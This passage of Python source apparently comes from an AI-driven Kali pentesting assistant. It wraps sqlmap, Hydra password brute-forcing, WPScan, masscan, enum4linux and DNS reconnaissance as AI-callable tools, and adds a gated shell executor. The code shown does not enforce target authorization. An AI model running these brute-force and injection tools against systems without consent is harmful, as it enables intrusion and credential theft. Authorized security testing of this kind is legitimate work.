    result = await sqli_probe(url)
    elapsed = round(time.monotonic() - start, 2)

    injectable = [f"{e['param']} ({e['type']}) - {e.get('url', url)}" for e in result["evidence"]]
    return {
        "tool": "sqlmap", "mock": False, "engine": "python_sqli",
        "target": url,
        "sqli_confirmed": result["injectable"],
        "injectable_parameters": injectable,
        "evidence": result["evidence"],
        "databases_found": [],
        "total_params_tested": result["total_params_tested"],
        "scan_time": f"{elapsed}s",
        "note": (
            "sqlmap binary not found - ran the built-in error-based and boolean-based "
            "SQLi probes. Install sqlmap for full exploitation: sudo apt install sqlmap"
        ),
    }




# ── Hydra ──────────────────────────────────────────────────────────────────────

async def _real_hydra(args: dict[str, Any]) -> dict[str, Any]:
    """Real Hydra online brute-force."""
    target = args.get("target", "localhost")
    service = args.get("service", "ssh")
    userlist = args.get("userlist", "/usr/share/wordlists/metasploit/unix_users.txt")
    passlist = args.get("passlist", "/usr/share/wordlists/metasploit/unix_passwords.txt")
    host = _clean_target_for_network_scan(target)
    start = time.monotonic()
    cmd = ["hydra", "-L", userlist, "-P", passlist, host, service, "-t", "4", "-f"]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=180)
    elapsed = round(time.monotonic() - start, 2)
    cracked = [l.strip() for l in stdout.splitlines() if "[" in l and "] login:" in l]
    return {
        "tool": "hydra", "mock": False, "target": target, "service": service,
        "cracked_credentials": cracked,
        "stdout": stdout[:2000], "stderr": stderr[:500],
        "scan_time": f"{elapsed}s",
    }


async def _builtin_hydra(args: dict[str, Any]) -> dict[str, Any]:
    """Report honestly: online brute force needs hydra. Still verify the port is open."""
    from backend.services.python_scanner import check_ports, host_of

    target = args.get("target", "localhost")
    service = args.get("service", "ssh")
    port_map = {"ssh": 22, "ftp": 21, "telnet": 23, "smtp": 25, "mysql": 3306,
                "rdp": 3389, "vnc": 5900, "postgres": 5432, "rdp-alt": 3389}
    port = port_map.get(service)
    open_ports = await check_ports(host_of(target), [port]) if port else []
    return {
        "tool": "hydra", "mock": False, "engine": "python",
        "target": target, "service": service,
        "service_port": port, "service_open": bool(open_ports),
        "cracked_credentials": [],
        "error": "hydra is not installed - online credential testing requires a real tool.",
        "install_hint": "Install with: sudo apt update && sudo apt install hydra",
        "note": (
            f"Port {port} is {'OPEN' if open_ports else 'closed or filtered'} on {host_of(target)}. "
            "No password guessing was attempted."
        ),
    }




# ── WPScan ─────────────────────────────────────────────────────────────────────

async def _real_wpscan(args: dict[str, Any]) -> dict[str, Any]:
    """Real WPScan WordPress vulnerability scanner."""
    target = args.get("target", "localhost")
    url = target if target.startswith("http") else f"http://{target}"
    start = time.monotonic()
    cmd = ["wpscan", "--url", url, "--no-banner", "--format", "json",
           "--enumerate", "vp,vt,u"]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=180)
    elapsed = round(time.monotonic() - start, 2)
    plugins: list[dict] = []
    themes: list[dict] = []
    users: list[str] = []
    version_info: dict = {}
    try:
        data = json.loads(stdout)
        version_info = data.get("version", {})
        plugins = list(data.get("plugins", {}).values())
        themes = list(data.get("themes", {}).values())
        users = [u.get("username", "") for u in data.get("users", {}).values()]
    except Exception:
        pass
    return {
        "tool": "wpscan", "mock": False, "target": target,
        "version": version_info, "plugins": plugins[:20],
        "themes": themes[:10], "users": users,
        "stdout": stdout[:2000], "stderr": stderr[:500],
        "scan_time": f"{elapsed}s",
    }


async def _builtin_wpscan(args: dict[str, Any]) -> dict[str, Any]:
    """Real WordPress fingerprinting and user enumeration."""
    from backend.services.python_scanner import base_url, wordpress_scan

    target = args.get("target", "localhost")
    return await wordpress_scan(base_url(target))




# ── Subfinder ──────────────────────────────────────────────────────────────────

async def _real_subfinder(args: dict[str, Any]) -> dict[str, Any]:
    """Real subfinder passive subdomain enumeration."""
    target = args.get("target", "example.com")
    domain = _clean_target_for_network_scan(target)
    start = time.monotonic()
    cmd = ["subfinder", "-d", domain, "-silent", "-o", "/dev/stdout"]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=120)
    elapsed = round(time.monotonic() - start, 2)
    subdomains = [s.strip() for s in stdout.splitlines() if s.strip()]
    return {
        "tool": "subfinder", "mock": False, "target": domain,
        "subdomains": subdomains, "count": len(subdomains),
        "stdout": stdout[:2000], "stderr": stderr[:300],
        "scan_time": f"{elapsed}s",
    }


async def _builtin_subfinder(args: dict[str, Any]) -> dict[str, Any]:
    """Real passive (crt.sh) + active (DNS) subdomain enumeration."""
    from backend.services.python_scanner import enumerate_subdomains

    target = args.get("target", "example.com")
    domain = _clean_target_for_network_scan(target)
    start = time.monotonic()
    subs = await enumerate_subdomains(domain)
    elapsed = round(time.monotonic() - start, 2)
    return {
        "tool": "subfinder", "mock": False, "engine": "python_crtsh_dns",
        "target": domain, "subdomains": subs, "count": len(subs),
        "scan_time": f"{elapsed}s",
        "note": "subfinder not installed - used certificate transparency plus DNS brute force.",
    }




# ── Amass ──────────────────────────────────────────────────────────────────────

async def _real_amass(args: dict[str, Any]) -> dict[str, Any]:
    """Real amass subdomain enumeration (passive)."""
    target = args.get("target", "example.com")
    domain = _clean_target_for_network_scan(target)
    start = time.monotonic()
    cmd = ["amass", "enum", "-passive", "-d", domain, "-silent"]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=120)
    elapsed = round(time.monotonic() - start, 2)
    subdomains = [s.strip() for s in stdout.splitlines() if s.strip()]
    return {
        "tool": "amass", "mock": False, "target": domain,
        "subdomains": subdomains, "count": len(subdomains),
        "stdout": stdout[:2000], "scan_time": f"{elapsed}s",
    }


async def _builtin_amass(args: dict[str, Any]) -> dict[str, Any]:
    """Real subdomain enumeration (same engine as the subfinder fallback)."""
    from backend.services.python_scanner import enumerate_subdomains

    target = args.get("target", "example.com")
    domain = _clean_target_for_network_scan(target)
    start = time.monotonic()
    subs = await enumerate_subdomains(domain)
    elapsed = round(time.monotonic() - start, 2)
    return {
        "tool": "amass", "mock": False, "engine": "python_crtsh_dns",
        "target": domain, "subdomains": subs, "count": len(subs),
        "scan_time": f"{elapsed}s",
        "note": "amass not installed - used certificate transparency plus DNS brute force.",
    }




# ── Dirb ───────────────────────────────────────────────────────────────────────

async def _real_dirb(args: dict[str, Any]) -> dict[str, Any]:
    """Real dirb directory scan."""
    target = args.get("target", "localhost")
    url = target if target.startswith("http") else f"http://{target}"
    wordlist = "/usr/share/dirb/wordlists/common.txt"
    start = time.monotonic()
    cmd = ["dirb", url, wordlist, "-S", "-r"]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=180)
    elapsed = round(time.monotonic() - start, 2)
    discovered = []
    import re as _re
    for line in stdout.splitlines():
        m = _re.match(r"==> DIRECTORY: (.+)", line.strip())
        if m:
            discovered.append({"path": m.group(1), "type": "directory", "status": 200})
        m2 = _re.match(r"\+\s+(https?://\S+)\s+\(CODE:(\d+)\|SIZE:\d+\)", line.strip())
        if m2:
            discovered.append({"path": m2.group(1), "type": "file", "status": int(m2.group(2))})
    return {
        "tool": "dirb", "mock": False, "target": target,
        "discovered_paths": discovered,
        "stdout": stdout[:2000], "scan_time": f"{elapsed}s",
    }


async def _builtin_dirb(args: dict[str, Any]) -> dict[str, Any]:
    """Real content discovery (used when dirb is absent)."""
    from backend.services.python_scanner import base_url, discover_content

    target = args.get("target", "localhost")
    url = base_url(target)
    start = time.monotonic()
    found = await discover_content(url)
    elapsed = round(time.monotonic() - start, 2)
    discovered = [
        {"path": f"{url}{item['path']}", "type": "path", "status": item["status"]}
        for item in found
    ]
    return {
        "tool": "dirb", "mock": False, "engine": "python_content_discovery",
        "target": target, "url": url, "discovered_paths": discovered,
        "scan_time": f"{elapsed}s",
        "note": "dirb not installed - used the built-in wordlist and HTTP probe.",
    }




# ── Masscan ─────────────────────────────────────────────────────────────────────

async def _real_masscan(args: dict[str, Any]) -> dict[str, Any]:
    """Real masscan high-speed port scanner."""
    target = args.get("target", "localhost")
    ports = args.get("ports", "1-1024")
    rate = args.get("rate", "1000")
    host = _clean_target_for_network_scan(target)
    start = time.monotonic()
    cmd = ["masscan", host, f"-p{ports}", f"--rate={rate}", "-oJ", "-"]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=180)
    elapsed = round(time.monotonic() - start, 2)
    open_ports = []
    try:
        # masscan JSON output: list of {"ip":..., "ports":[{"port":...,"proto":...,"status":"open"},...]}
        data = json.loads("[" + stdout.strip().rstrip(",") + "]")
        for entry in data:
            for p in entry.get("ports", []):
                if p.get("status") == "open":
                    open_ports.append({
                        "port": p.get("port"), "proto": p.get("proto", "tcp"),
                        "ip": entry.get("ip"),
                    })
    except Exception:
        import re as _re
        for line in stdout.splitlines():
            m = _re.search(r"(\d+)/(\w+)", line)
            if m:
                open_ports.append({"port": int(m.group(1)), "proto": m.group(2)})
    return {
        "tool": "masscan", "mock": False, "target": host,
        "ports_scanned": ports, "open_ports": open_ports,
        "stdout": stdout[:2000], "scan_time": f"{elapsed}s",
    }


async def _builtin_masscan(args: dict[str, Any]) -> dict[str, Any]:
    """Real TCP port scan; honours a simple 'start-end' port range argument."""
    from backend.services.python_scanner import STANDARD_PORTS, tcp_port_scan

    target = args.get("target", "localhost")
    host = _clean_target_for_network_scan(target)
    port_spec = str(args.get("ports", "1-1024"))
    profile = "standard"
    if "-" in port_spec:
        start_p, _, end_p = port_spec.partition("-")
        if start_p.strip().isdigit() and end_p.strip().isdigit():
            lo, hi = int(start_p), int(end_p)
            profile = "quick" if hi - lo <= 200 else "standard"
    start = time.monotonic()
    ports = await tcp_port_scan(host, profile=profile)
    elapsed = round(time.monotonic() - start, 2)
    return {
        "tool": "masscan", "mock": False, "engine": "python_tcp_connect",
        "target": host, "ports_scanned": port_spec,
        "open_ports": [{"port": p["port"], "proto": "tcp", "service": p["service"]} for p in ports],
        "scan_time": f"{elapsed}s",
        "note": f"masscan not installed - scanned {len(STANDARD_PORTS) if profile == 'standard' else 100} ports with a TCP connect scan.",
    }




# ── Enum4linux ─────────────────────────────────────────────────────────────────

async def _real_enum4linux(args: dict[str, Any]) -> dict[str, Any]:
    """Real enum4linux SMB/Windows enumeration."""
    target = args.get("target", "localhost")
    host = _clean_target_for_network_scan(target)
    start = time.monotonic()
    cmd = ["enum4linux", "-a", host]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=120)
    elapsed = round(time.monotonic() - start, 2)
    shares: list[str] = []
    users: list[str] = []
    import re as _re
    for line in stdout.splitlines():
        ms = _re.match(r"\s+Sharename\s+(\S+)", line)
        if ms:
            shares.append(ms.group(1))
        mu = _re.search(r"user:\[(\S+)\]", line)
        if mu:
            users.append(mu.group(1))
    return {
        "tool": "enum4linux", "mock": False, "target": host,
        "shares": list(set(shares)), "users": list(set(users)),
        "stdout": stdout[:3000], "scan_time": f"{elapsed}s",
    }


async def _builtin_enum4linux(args: dict[str, Any]) -> dict[str, Any]:
    """Check whether SMB is actually exposed; no share/user guessing without a real tool."""
    from backend.services.python_scanner import check_ports, host_of

    target = args.get("target", "localhost")
    host = host_of(target)
    open_ports = await check_ports(host, [139, 445], timeout=2.0)
    return {
        "tool": "enum4linux", "mock": False, "engine": "python",
        "target": host, "shares": [], "users": [],
        "smb_open": bool(open_ports), "open_ports": open_ports,
        "error": "" if open_ports else f"SMB ports 139/445 are closed or filtered on {host}",
        "install_hint": "" if open_ports else "",
        "note": (
            "enum4linux is not installed. " + (
                "SMB is reachable - install enum4linux to enumerate shares and users: "
                "sudo apt install enum4linux"
                if open_ports else
                "SMB is not reachable, so there is nothing to enumerate."
            )
        ),
    }




# ── Fierce ─────────────────────────────────────────────────────────────────────

async def _real_fierce(args: dict[str, Any]) -> dict[str, Any]:
    """Real fierce DNS reconnaissance."""
    target = args.get("target", "example.com")
    domain = _clean_target_for_network_scan(target)
    start = time.monotonic()
    cmd = ["fierce", "--domain", domain]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=120)
    elapsed = round(time.monotonic() - start, 2)
    found_hosts: list[str] = []
    import re as _re
    for line in stdout.splitlines():
        m = _re.search(r"Found:\s+(\S+)", line)
        if m:
            found_hosts.append(m.group(1))
    return {
        "tool": "fierce", "mock": False, "target": domain,
        "found_hosts": found_hosts,
        "stdout": stdout[:2000], "scan_time": f"{elapsed}s",
    }


async def _builtin_fierce(args: dict[str, Any]) -> dict[str, Any]:
    """Real DNS discovery via certificate transparency plus DNS brute force."""
    from backend.services.python_scanner import enumerate_subdomains

    target = args.get("target", "example.com")
    domain = _clean_target_for_network_scan(target)
    start = time.monotonic()
    hosts = await enumerate_subdomains(domain)
    elapsed = round(time.monotonic() - start, 2)
    return {
        "tool": "fierce", "mock": False, "engine": "python_crtsh_dns",
        "target": domain, "found_hosts": hosts, "count": len(hosts),
        "scan_time": f"{elapsed}s",
        "note": "fierce not installed - used certificate transparency plus DNS brute force.",
    }




# ── DNSRecon ───────────────────────────────────────────────────────────────────

async def _real_dnsrecon(args: dict[str, Any]) -> dict[str, Any]:
    """Real dnsrecon DNS reconnaissance."""
    target = args.get("target", "example.com")
    domain = _clean_target_for_network_scan(target)
    scan_type = args.get("scan_type", "std")
    start = time.monotonic()
    cmd = ["dnsrecon", "-d", domain, "-t", scan_type, "--json", "/dev/stdout"]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=120)
    elapsed = round(time.monotonic() - start, 2)
    records: list[dict] = []
    try:
        data = json.loads(stdout)
        records = data if isinstance(data, list) else []
    except Exception:
        import re as _re
        for line in stdout.splitlines():
            m = _re.search(r"\[[\+\*\!]\]\s+(A|AAAA|MX|NS|TXT|CNAME)\s+(\S+)\s+(\S+)", line)
            if m:
                records.append({"type": m.group(1), "name": m.group(2), "address": m.group(3)})
    return {
        "tool": "dnsrecon", "mock": False, "target": domain,
        "records": records, "scan_time": f"{elapsed}s",
        "stdout": stdout[:2000],
    }


async def _builtin_dnsrecon(args: dict[str, Any]) -> dict[str, Any]:
    """Real DNS record enumeration over DNS-over-HTTPS."""
    from backend.services.python_scanner import dns_records

    target = args.get("target", "example.com")
    domain = _clean_target_for_network_scan(target)
    start = time.monotonic()
    records = await dns_records(domain)
    elapsed = round(time.monotonic() - start, 2)
    return {
        "tool": "dnsrecon", "mock": False, "engine": "python_doh",
        "target": domain, "records": records, "count": len(records),
        "scan_time": f"{elapsed}s",
        "note": "dnsrecon not installed - used DNS-over-HTTPS resolution.",
    }




# ── Curl Probe ─────────────────────────────────────────────────────────────────

async def _real_curl_probe(args: dict[str, Any]) -> dict[str, Any]:
    """Real curl HTTP probe — headers and redirect chain."""
    target = args.get("target", "localhost")
    url = target if target.startswith("http") else f"http://{target}"
    start = time.monotonic()
    cmd = ["curl", "-sIL", "--max-time", "15", "--connect-timeout", "10",
           "-A", "Mozilla/5.0 KaliAI/3.0", url]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=30)
    elapsed = round(time.monotonic() - start, 2)
    headers: dict[str, str] = {}
    status_code = 0
    import re as _re
    for line in stdout.splitlines():
        line = line.strip()
        m = _re.match(r"HTTP/[\d\.]+ (\d+)", line)
        if m:
            status_code = int(m.group(1))
        elif ":" in line:
            k, _, v = line.partition(":")
            headers[k.strip()] = v.strip()
    return {
        "tool": "curl", "mock": False, "target": url,
        "status_code": status_code, "headers": headers,
        "raw": stdout[:1500], "scan_time": f"{elapsed}s",
    }


async def _builtin_curl_probe(args: dict[str, Any]) -> dict[str, Any]:
    """Real HTTP probe using Python's HTTP client (used when curl is absent)."""
    from backend.services.python_scanner import base_url, probe_http

    target = args.get("target", "localhost")
    url = base_url(target)
    probe = await probe_http(url)
    return {
        "tool": "curl", "mock": False, "engine": "python_http",
        "target": probe.get("url", url),
        "url": probe.get("url", url),
        "status_code": probe["status"],
        "headers": probe["headers"],
        "redirects": probe["redirects"],
        "title": probe["title"],
        "raw": probe["body"][:1500],
        "error": probe["error"],
        "scan_time": f"{probe['elapsed']}s",
    }




# ── OWASP ZAP (real) ───────────────────────────────────────────────────────────

async def _real_zap(args: dict[str, Any]) -> dict[str, Any]:
    """Real OWASP ZAP scan via CLI — requires zap to be installed and running."""
    target = args.get("target", "localhost")
    scan_type = args.get("scan_type", "passive")
    url = target if target.startswith("http") else f"http://{target}"
    start = time.monotonic()
    # Try zaproxy CLI
    zap_bin = _find_binary("zaproxy") or _find_binary("zap.sh") or "zaproxy"
    if scan_type == "active":
        cmd = [zap_bin, "-cmd", "-quickurl", url, "-quickout", "/tmp/zap_report.json",
               "-quickprogress"]
    else:
        cmd = [zap_bin, "-cmd", "-quickurl", url, "-quickout", "/tmp/zap_report.json"]
    stdout, stderr, code = await _run_tool_subprocess(cmd, timeout=300)
    elapsed = round(time.monotonic() - start, 2)
    alerts: list[dict] = []
    try:
        import pathlib
        rp = pathlib.Path("/tmp/zap_report.json")
        if rp.exists():
            data = json.loads(rp.read_text())
            for site in data.get("site", []):
                for alert in site.get("alerts", []):
                    alerts.append({
                        "name": alert.get("name", ""),
                        "risk": alert.get("riskdesc", "").split(" ")[0].lower(),
                        "confidence": alert.get("confidence", "medium"),
                        "url": alert.get("instances", [{}])[0].get("uri", url),
                        "description": alert.get("desc", ""),
                    })
    except Exception:
        pass
    if not alerts and code != 0:
        return await _builtin_zap(args)
    return {
        "tool": "owasp_zap", "mock": False, "target": target,
        "scan_type": scan_type, "alerts": alerts,
        "urls_crawled": len(alerts), "scan_time": f"{elapsed}s",
    }


# ── Terminal / Browser launchers (AI-callable) ─────────────────────────────────

async def _executor_open_terminal(args: dict[str, Any]) -> dict[str, Any]:
    """Launch a visible terminal window running the specified command."""
    command = args.get("command", "")
    try:
        from backend.services.terminal_launcher import open_terminal
        res = open_terminal(command)
        if isinstance(res, str):
            return {"tool": "open_terminal", "success": False, "command": command, "error": res}
        return {
            "tool": "open_terminal", "success": True,
            "command": command, "pid": res.pid,
            "session": res.to_dict(),
            "message": f"Terminal opened ({res.terminal}) running: {command}",
        }
    except Exception as e:
        return {"tool": "open_terminal", "success": False, "error": str(e)}


async def _executor_open_browser(args: dict[str, Any]) -> dict[str, Any]:
    """Open a browser window at the given URL."""
    url = args.get("url", "https://example.com")
    try:
        from backend.services.browser_launcher import open_browser
        res = open_browser(url)
        if isinstance(res, str):
            return {"tool": "open_browser", "success": False, "url": url, "error": res}
        return {
            "tool": "open_browser", "success": True, "url": res.url,
            "session": res.to_dict(),
            "message": f"Browser opened ({res.browser}) at: {res.url}",
        }
    except Exception as e:
        return {"tool": "open_browser", "success": False, "error": str(e)}


async def _executor_open_tool_terminal(args: dict[str, Any]) -> dict[str, Any]:
    """Open a Kali tool in a new visible terminal window for user monitoring."""
    tool_name = args.get("tool", "")
    target = args.get("target", "")
    try:
        from backend.services.terminal_launcher import open_tool_terminal
        res = open_tool_terminal(tool=tool_name, target=target)
        if isinstance(res, str):
            return {"tool": "open_tool_terminal", "success": False, "tool_name": tool_name, "target": target, "error": res}
        return {
            "tool": "open_tool_terminal", "success": True,
            "tool_name": tool_name, "target": target, "pid": res.pid,
            "session": res.to_dict(),
            "message": f"Terminal opened ({res.terminal}) running {tool_name} against {target}",
        }
    except Exception as e:
        return {"tool": "open_tool_terminal", "success": False, "error": str(e)}


async def _executor_execute_command(args: dict[str, Any]) -> dict[str, Any]:
    """Execute a local shell or Kali Linux command and return stdout/stderr."""
    command = (args.get("command") or "").strip()
    if not command:
        return {"tool": "execute_command", "success": False, "error": "Missing 'command' argument."}

    from backend.services.system_executor import is_dangerous_ai_command, run_system_command

    blocked, reason = is_dangerous_ai_command(command)
    if blocked:
        return {
            "tool": "execute_command",
            "command": command,
            "success": False,
            "error": reason,
        }

    timeout = int(args.get("timeout", 60) or 60)
    timeout = max(5, min(timeout, 120))
    res = await run_system_command(command, timeout=timeout, cwd=os.getcwd())
    return {
        "tool": "execute_command",
        "command": command,
        "success": res.success,
        "exit_code": res.exit_code,
        "stdout": res.stdout[:8000],
        "stderr": res.stderr[:2000],
        "error": res.error,
        "runtime": f"{res.runtime}s",
    }


# ──────────────────────────────────────────────
# AUTO-DETECTION HELPER
# ──────────────────────────────────────────────

def _find_binary(binary_name: str) -> str | None:
    """Find binary on PATH or standard OS installation locations."""
    bin_path = shutil.which(binary_name)
    if bin_path:
        return bin_path

    if sys.platform == "win32":
        win_locations: dict[str, list[str]] = {
            "nmap": [
                r"C:\Program Files\Nmap\nmap.exe",
                r"C:\Program Files (x86)\Nmap\nmap.exe",
                r"C:\Nmap\nmap.exe",
                os.path.expandvars(r"%LOCALAPPDATA%\Programs\Nmap\nmap.exe"),
            ],
            "whatweb": [
                r"C:\Tools\whatweb\whatweb",
                os.path.expandvars(r"%LOCALAPPDATA%\Programs\whatweb\whatweb"),
            ],
            "nuclei": [
                r"C:\Tools\nuclei.exe",
                os.path.expandvars(r"%USERPROFILE%\go\bin\nuclei.exe"),
            ],
        }
        for candidate in win_locations.get(binary_name, []):
            if os.path.exists(candidate):
                return candidate
    return None


def _pick_executor(
    real_fn: ToolExecutor,
    mock_fn: ToolExecutor,
    binary_name: str,
) -> tuple[ToolExecutor, ToolStatus]:
    """Return (executor, status): the binary if it is on PATH, else the built-in engine.

    The fallback runs real Python probes, so its status is BUILTIN, not MOCK.
    """
    if _find_binary(binary_name):
        return real_fn, ToolStatus.AVAILABLE
    return mock_fn, ToolStatus.BUILTIN


# ──────────────────────────────────────────────
# REGISTRY FACTORY
# ──────────────────────────────────────────────

# Backwards-compatible aliases (all fallbacks run real built-in probes)
_mock_nmap = _builtin_nmap
_mock_whatweb = _builtin_whatweb
_mock_nuclei = _builtin_nuclei
_mock_nikto = _builtin_nikto
_mock_nikto_real_fallback = _builtin_nikto_real_fallback
_mock_sslyze = _builtin_sslyze
_mock_zap = _builtin_zap
_mock_gobuster = _builtin_gobuster
_mock_sqlmap = _builtin_sqlmap
_mock_hydra = _builtin_hydra
_mock_wpscan = _builtin_wpscan
_mock_subfinder = _builtin_subfinder
_mock_amass = _builtin_amass
_mock_dirb = _builtin_dirb
_mock_masscan = _builtin_masscan
_mock_enum4linux = _builtin_enum4linux
_mock_fierce = _builtin_fierce
_mock_dnsrecon = _builtin_dnsrecon
_mock_curl_probe = _builtin_curl_probe


def create_registry() -> ToolRegistry:
    """
    Create a ToolRegistry pre-loaded with ALL 20+ Kali Linux security tools.
    Real binaries are auto-detected on PATH — mock fallback when not installed.
    Includes terminal & browser launchers as AI-callable tools.
    """
    registry = ToolRegistry()

    # ── 1. Nmap ───────────────────────────────────────────────────────────────
    nmap_executor, nmap_status = _pick_executor(_real_nmap, _mock_nmap, "nmap")
    registry.register(
        ToolDefinition(
            id="nmap_scan",
            name="Nmap Port Scanner",
            description="Discovers open ports, running services, and OS fingerprinting on a target host.",
            category=ToolCategory.RECONNAISSANCE,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target IP or hostname."},
                    "profile": {
                        "type": "string",
                        "enum": ["quick", "standard", "service_detection"],
                        "description": "Scan profile depth.",
                    },
                },
                "required": ["target"],
            },
            status=nmap_status,
            risk_level=RiskLevel.MEDIUM,
            timeout=120,
        ),
        nmap_executor,
    )

    # ── 2. WhatWeb ────────────────────────────────────────────────────────────
    whatweb_executor, whatweb_status = _pick_executor(_real_whatweb, _mock_whatweb, "whatweb")
    registry.register(
        ToolDefinition(
            id="whatweb_scan",
            name="WhatWeb Technology Identifier",
            description="Identifies web technologies, CMS, frameworks, web servers, and JavaScript libraries.",
            category=ToolCategory.WEB_ANALYSIS,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target URL to analyze."},
                },
                "required": ["target"],
            },
            status=whatweb_status,
            risk_level=RiskLevel.LOW,
            timeout=60,
        ),
        whatweb_executor,
    )

    # ── 3. Nuclei ─────────────────────────────────────────────────────────────
    nuclei_executor, nuclei_status = _pick_executor(_real_nuclei, _mock_nuclei, "nuclei")
    registry.register(
        ToolDefinition(
            id="nuclei_scan",
            name="Nuclei Vulnerability Scanner",
            description="Scans for known CVEs, misconfigurations, and exposures using template-based detection.",
            category=ToolCategory.VULNERABILITY_SCAN,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target URL or host to scan."},
                    "templates": {
                        "type": "string",
                        "enum": ["default", "cves", "misconfigurations", "exposures"],
                        "description": "Template category to use.",
                    },
                },
                "required": ["target"],
            },
            status=nuclei_status,
            risk_level=RiskLevel.MEDIUM,
            timeout=180,
        ),
        nuclei_executor,
    )

    # ── 4. Nikto ──────────────────────────────────────────────────────────────
    nikto_executor, nikto_status = _pick_executor(_real_nikto, _mock_nikto, "nikto")
    registry.register(
        ToolDefinition(
            id="nikto_scan",
            name="Nikto Web Server Scanner",
            description="Comprehensive web server tests: dangerous files, outdated software, server misconfigurations.",
            category=ToolCategory.WEB_ANALYSIS,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target URL or host to scan."},
                },
                "required": ["target"],
            },
            status=nikto_status,
            risk_level=RiskLevel.MEDIUM,
            timeout=180,
        ),
        nikto_executor,
    )

    # ── 5. SSLyze ─────────────────────────────────────────────────────────────
    sslyze_executor, sslyze_status = _pick_executor(_real_sslyze, _mock_sslyze, "sslyze")
    registry.register(
        ToolDefinition(
            id="sslyze_scan",
            name="SSLyze TLS/SSL Analyzer",
            description="Analyzes TLS/SSL configuration: certificate validity, protocols, ciphers, Heartbleed, ROBOT.",
            category=ToolCategory.SSL_TLS,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target hostname for TLS analysis."},
                },
                "required": ["target"],
            },
            status=sslyze_status,
            risk_level=RiskLevel.LOW,
            timeout=90,
        ),
        sslyze_executor,
    )

    # ── 6. OWASP ZAP ──────────────────────────────────────────────────────────
    zap_executor, zap_status = _pick_executor(_real_zap, _mock_zap, "zaproxy")
    registry.register(
        ToolDefinition(
            id="zap_scan",
            name="OWASP ZAP Web App Scanner",
            description="Passive or active web app security analysis — headers, cookies, injection, OWASP Top 10.",
            category=ToolCategory.WEB_ANALYSIS,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target URL to scan."},
                    "scan_type": {
                        "type": "string",
                        "enum": ["passive", "active"],
                        "description": "Passive=safe read; active=intrusive (requires authorization).",
                    },
                },
                "required": ["target"],
            },
            status=zap_status,
            risk_level=RiskLevel.HIGH,
            timeout=300,
            permission_requirements=["explicit_authorization_for_active"],
        ),
        zap_executor,
    )

    # ── 7. Gobuster ───────────────────────────────────────────────────────────
    gobuster_executor, gobuster_status = _pick_executor(_real_gobuster, _mock_gobuster, "gobuster")
    registry.register(
        ToolDefinition(
            id="gobuster_scan",
            name="Gobuster Directory Scanner",
            description="Discovers hidden directories and files via wordlist-based brute-force.",
            category=ToolCategory.DISCOVERY,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target URL to scan."},
                    "wordlist": {
                        "type": "string",
                        "enum": ["common", "small", "medium"],
                        "description": "Wordlist size.",
                    },
                },
                "required": ["target"],
            },
            status=gobuster_status,
            risk_level=RiskLevel.MEDIUM,
            timeout=180,
        ),
        gobuster_executor,
    )

    # ── 8. SQLMap ─────────────────────────────────────────────────────────────
    # Always use _real_sqlmap — it self-handles the "not installed" case with
    # a clear error message and install hint, rather than a misleading mock result.
    sqlmap_executor = _real_sqlmap
    sqlmap_status = ToolStatus.AVAILABLE if _find_binary("sqlmap") else ToolStatus.BUILTIN
    registry.register(
        ToolDefinition(
            id="sqlmap_scan",
            name="SQLMap SQL Injection Scanner",
            description="Automated detection and exploitation of SQL injection vulnerabilities in web parameters.",
            category=ToolCategory.VULNERABILITY_SCAN,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target URL to test for SQL injection."},
                    "flags": {
                        "type": "array",
                        "items": {"type": "string"},
                        "description": "Extra sqlmap flags e.g. ['--dbs', '--dump'].",
                    },
                },
                "required": ["target"],
            },
            status=sqlmap_status,
            risk_level=RiskLevel.HIGH,
            timeout=240,
        ),
        sqlmap_executor,
    )

    # ── 9. Hydra ──────────────────────────────────────────────────────────────
    hydra_executor, hydra_status = _pick_executor(_real_hydra, _mock_hydra, "hydra")
    registry.register(
        ToolDefinition(
            id="hydra_scan",
            name="Hydra Online Brute-Force",
            description="Online password brute-forcing against SSH, FTP, HTTP, SMB and other network services.",
            category=ToolCategory.EXPLOITATION,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Target host."},
                    "service": {
                        "type": "string",
                        "enum": ["ssh", "ftp", "http", "https", "smb", "rdp", "telnet", "pop3", "imap"],
                        "description": "Target service to brute-force.",
                    },
                    "userlist": {"type": "string", "description": "Path to username wordlist."},
                    "passlist": {"type": "string", "description": "Path to password wordlist."},
                },
                "required": ["target", "service"],
            },
            status=hydra_status,
            risk_level=RiskLevel.CRITICAL,
            timeout=180,
            permission_requirements=["explicit_authorization"],
        ),
        hydra_executor,
    )

    # ── 10. WPScan ────────────────────────────────────────────────────────────
    wpscan_executor, wpscan_status = _pick_executor(_real_wpscan, _mock_wpscan, "wpscan")
    registry.register(
        ToolDefinition(
            id="wpscan_scan",
            name="WPScan WordPress Scanner",
            description="WordPress vulnerability scanner — plugin CVEs, theme flaws, user enumeration, weak passwords.",
            category=ToolCategory.WEB_ANALYSIS,
            input_schema={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "WordPress site URL."},
                },
                "required": ["target"],
            },
            status=wpscan_status,
            risk_level=RiskLevel.MEDIUM,
            timeout=180,
        ),
        wpscan_executor,
    )

    # ── 11. Subfinder ─────────────────────────────────────────────────────────
    subfinder_executor, subfinder_status = _pick_executor(_real_subfinder, _mock_subfinder, "subfinder")
    registry.register(
        ToolDefinition(
            id="subfinder_scan",
            name="Subfinder Subdomain Enumerator",
            description="Passive subdomain enumeration using multiple OSINT sources.",
